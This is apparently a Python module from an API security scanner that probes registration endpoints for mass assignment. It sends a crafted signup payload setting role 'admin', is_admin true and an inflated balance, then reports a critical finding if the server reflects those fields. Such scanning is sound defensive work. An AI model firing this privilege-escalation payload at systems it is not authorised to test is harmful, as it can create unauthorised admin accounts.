"""API6:2023 — mass assignment."""

from __future__ import annotations

import json
import uuid

from api_hunter.core.finding import Finding, Severity
from api_hunter.modules.base import BaseModule


class MassAssignModule(BaseModule):
    name = "mass_assign"
    owasp_id = "API6:2023"
    description = "Unrestricted Access to Sensitive Business Flows / mass assignment"

    def run(self) -> list[Finding]:
        paths = {"/api/register"}
        for method, path in self.routes:
            if method == "POST" and "register" in path.lower():
                paths.add(path)
        suffix = uuid.uuid4().hex[:10]
        username = f"ma_{suffix}"
        payload = {
            "username": username,
            "email": f"{username}@scan.local",
            "password": "ScanPass!9",
            "role": "admin",
            "is_admin": True,
            "balance": 999999,
        }
        for path in paths:
            try:
                r = self.session.post(
                    path,
                    json=payload,
                    headers={"Content-Type": "application/json"},
                )
            except Exception:
                continue
            if r.status_code not in (200, 201):
                continue
            try:
                data = r.json()
            except (json.JSONDecodeError, ValueError):
                continue
            if not isinstance(data, dict):
                continue
            try:
                balance_val = int(data.get("balance") or 0)
            except (ValueError, TypeError):
                balance_val = 0
            elevated = (
                str(data.get("role", "")).lower() == "admin"
                or data.get("is_admin") is True
                or balance_val >= 999999
            )
            if elevated:
                self.add_finding(
                    Finding(
                        module=self.name,
                        owasp_id=self.owasp_id,
                        title="Mass assignment: privileged fields accepted on register",
                        severity=Severity.CRITICAL,
                        endpoint=path,
                        method="POST",
                        description="Server reflected admin role, is_admin, or inflated balance from client-supplied fields.",
                        evidence=str({k: data.get(k) for k in ("role", "is_admin", "balance", "password")})[
                            :400
                        ],
                        remediation="Use DTOs / allow-lists; never bind role or financial fields from user input.",
                    ),
                )
                break
        return self.findings
